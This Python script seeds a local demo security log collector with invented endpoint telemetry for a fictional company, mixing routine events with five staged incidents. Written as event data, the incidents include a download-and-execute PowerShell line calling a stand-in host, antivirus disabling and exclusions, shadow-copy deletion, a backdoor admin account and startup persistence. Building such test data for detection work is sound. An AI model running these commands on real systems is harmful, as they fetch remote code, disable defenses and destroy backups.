"""Fills the local demo collector with a made-up office: Acme Logistics.
Every name, address and event here is invented. Nothing comes from a real network."""
import json, random, sys, urllib.request, datetime as dt, os

RUN = sys.argv[1]
BASE = "http://127.0.0.1:8443"
random.seed(7)
keys = dict(l.split() for l in open(os.path.join(RUN, "agent-keys.txt")) if l.strip())
NOW = dt.datetime.now(dt.timezone.utc).replace(microsecond=0)

def ts(minutes_ago):
    return (NOW - dt.timedelta(minutes=minutes_ago)).strftime("%Y-%m-%dT%H:%M:%S.000Z")

def post(path, body, key=None, query=""):
    req = urllib.request.Request(BASE + path + query, data=json.dumps(body).encode(), method="POST",
                                 headers={"Content-Type": "application/json", **({"X-Api-Key": key} if key else {})})
    return json.loads(urllib.request.urlopen(req).read() or b"{}")

PCS = {  # host: (nickname, user, ip, model)
    "FRONTDESK-01": ("Front desk", "alice", "10.0.0.21", "OptiPlex 7010"),
    "ACCOUNTS-02": ("Accounts", "bob", "10.0.0.22", "ThinkCentre M70q"),
    "MANAGER-03": ("Manager", "carol", "10.0.0.23", "EliteBook 840 G9"),
    "WAREHOUSE-04": ("Warehouse", "dave", "10.0.0.24", "OptiPlex 3000"),
    "BOARDROOM-05": ("Boardroom", "erin", "10.0.0.25", "NUC 12 Pro"),
}
W = "C:\\Windows\\System32\\"
PF = "C:\\Program Files\\"
APPS = [
    (PF + "Google\\Chrome\\Application\\chrome.exe", "\"chrome.exe\""),
    (PF + "Microsoft Office\\root\\Office16\\OUTLOOK.EXE", "\"OUTLOOK.EXE\""),
    (PF + "Microsoft Office\\root\\Office16\\EXCEL.EXE", "\"EXCEL.EXE\" /dde"),
    (PF + "Microsoft Office\\root\\Office16\\WINWORD.EXE", "\"WINWORD.EXE\" /n"),
    (W + "notepad.exe", "notepad.exe"),
    (W + "svchost.exe", "svchost.exe -k netsvcs -p"),
]

def normal_day(host):
    nick, user, ip, _ = PCS[host]
    ev = []
    for m in sorted(random.sample(range(20, 2160), 90), reverse=True):
        r = random.random()
        if r < 0.25:
            ev.append({"type": "logon", "host": host, "ts": ts(m), "outcome": "success", "user": user, "domain": "ACME",
                       "logon_type": random.choice(["2", "7", "11"]), "src_ip": "-", "src_host": host})
        elif r < 0.85:
            img, cmd = random.choice(APPS)
            ev.append({"type": "process", "host": host, "ts": ts(m), "image": img, "cmdline": cmd,
                       "parent": "C:\\Windows\\explorer.exe", "user": user, "pid": hex(random.randint(4000, 40000)), "ppid": "0x1a2c"})
        else:
            ev.append({"type": "dns", "host": host, "ts": ts(m), "query": random.choice(
                ["outlook.office365.com", "www.google.com", "login.microsoftonline.com", "acme-logistics.example"]),
                "image": APPS[0][0], "result": "93.184.215.14;"})
    return ev

def inventory(host):
    nick, user, ip, model = PCS[host]
    return {"host": host, "os": "Windows 11 Pro", "release": "24H2", "build": "26100.2605", "domain": "ACME",
            "model": model, "booted": ts(600), "last_user": "ACME\\" + user, "logon_audit": "Success and Failure",
            "isolated": False, "shares": [], "printers": [{"name": "Office printer", "share": ""}],
            "net_printers": [{"name": "Office printer", "driver": "HP Universal Printing PCL 6", "address": "10.0.0.40"}],
            "neighbors": [{"ip": "10.0.0.1", "mac": "aa-bb-cc-00-00-01"}, {"ip": "10.0.0.40", "mac": "00-1b-a9-00-00-40"}],
            "network": [{"name": "Ethernet", "mac": "AABBCC00" + ip.split(".")[-1].zfill(4), "ips": [ip],
                         "gateway": ["10.0.0.1"], "dns": ["10.0.0.1"]}],
            "apps": [{"name": n, "version": v, "publisher": p, "installed": "20260301"} for n, v, p in [
                ("Google Chrome", "143.0.7499.41", "Google LLC"), ("Microsoft 365 Apps for business", "16.0.19328", "Microsoft Corporation"),
                ("7-Zip 24.09 (x64)", "24.09", "Igor Pavlov"), ("Adobe Acrobat Reader", "25.001.20937", "Adobe")]],
            "connections": [{"local": ip + ":50122", "remote": "10.0.0.20:8443", "process": "logdriftagent"}],
            "listening": [{"address": "0.0.0.0:135", "process": "svchost"}, {"address": "0.0.0.0:445", "process": "System"}],
            "admins": ["ACME\\Domain Admins", "Administrator"]}

# --- the incidents -------------------------------------------------------
def proc(host, m, image, cmd, parent, user, pid, ppid):
    return {"type": "process", "host": host, "ts": ts(m), "image": image, "cmdline": cmd, "parent": parent,
            "user": user, "pid": pid, "ppid": ppid}

attacks = {h: [] for h in PCS}
# 1. Phishing attachment on the front desk: Outlook -> Word macro -> encoded PowerShell -> dropper in Temp -> persistence
FD, T = "FRONTDESK-01", "C:\\Users\\alice\\AppData\\Local\\Temp\\"
attacks[FD] += [
    proc(FD, 95, PF + "Microsoft Office\\root\\Office16\\WINWORD.EXE", "\"WINWORD.EXE\" /n \"" + T + "Invoice_88213.docm\"",
         PF + "Microsoft Office\\root\\Office16\\OUTLOOK.EXE", "alice", "0x2210", "0x1f40"),
    proc(FD, 94, W + "WindowsPowerShell\\v1.0\\powershell.exe",
         "powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
         PF + "Microsoft Office\\root\\Office16\\WINWORD.EXE", "alice", "0x2a3c", "0x2210"),
    {"type": "posh", "host": FD, "ts": ts(94), "path": "",
     "script": "IEX (New-Object Net.WebClient).DownloadString('http://update-check.example/s.ps1')"},
    proc(FD, 93, T + "svchost32.exe", T + "svchost32.exe /silent", W + "WindowsPowerShell\\v1.0\\powershell.exe", "alice", "0x31b8", "0x2a3c"),
    {"type": "scheduled_task", "host": FD, "ts": ts(92), "task_name": "\\Microsoft\\Windows\\UpdateCheck", "by": "alice"},
    {"type": "dns", "host": FD, "ts": ts(92), "query": "update-check.example", "image": T + "svchost32.exe", "result": "203.0.113.50;"},
]
# 2. Password guessing against the accounts PC over the network, then a success
AC = "ACCOUNTS-02"
for i in range(9):
    attacks[AC].append({"type": "logon", "host": AC, "ts": ts(240 - i), "outcome": "failure", "user": "administrator", "domain": "ACCOUNTS-02",
                        "logon_type": "3", "src_ip": "10.0.0.66", "src_host": "UNKNOWN-LAPTOP", "status": "0xc000006d", "sub_status": "0xc000006a"})
attacks[AC].append({"type": "logon", "host": AC, "ts": ts(230), "outcome": "success", "user": "administrator", "domain": "ACCOUNTS-02",
                    "logon_type": "3", "src_ip": "10.0.0.66", "src_host": "UNKNOWN-LAPTOP"})
attacks[AC].append(proc(AC, 228, "C:\\Windows\\PSEXESVC.exe", "C:\\Windows\\PSEXESVC.exe", W + "services.exe", "SYSTEM", "0x1c0c", "0x2a4"))
# 3. A backdoor account on the manager's laptop
MG = "MANAGER-03"
attacks[MG] += [
    {"type": "new_user", "host": MG, "ts": ts(180), "user": "svc-backup", "by": "carol"},
    {"type": "group_change", "host": MG, "ts": ts(179), "user": "svc-backup", "group": "Administrators", "by": "carol"},
    {"type": "posh", "host": MG, "ts": ts(175), "path": "", "script": "Add-MpPreference -ExclusionPath 'C:\\ProgramData\\svc'"},
]
# 4. Ransomware precursors in the warehouse
WH = "WAREHOUSE-04"
attacks[WH] += [
    {"type": "posh", "host": WH, "ts": ts(41), "path": "", "script": "Set-MpPreference -DisableRealtimeMonitoring $true"},
    proc(WH, 40, W + "vssadmin.exe", "vssadmin.exe delete shadows /all /quiet", W + "cmd.exe", "dave", "0x1d88", "0x1a10"),
    {"type": "log_cleared", "host": WH, "ts": ts(39)},
]
# 5. Persistence through the startup folder on the boardroom PC
BR = "BOARDROOM-05"
attacks[BR] += [{"type": "file_change", "host": BR, "ts": ts(300), "change": "added",
                 "path": "C:\\Users\\erin\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\helper.lnk"}]

for host in PCS:
    if host in sys.argv[2:]:
        continue
    key = keys[host]
    post("/agent/inventory", inventory(host), key)
    evs = sorted(normal_day(host) + attacks[host], key=lambda e: e["ts"])
    for i in range(0, len(evs), 50):
        r = post("/ingest", evs[i:i + 50], key)
    print(host, len(evs), "events", r)
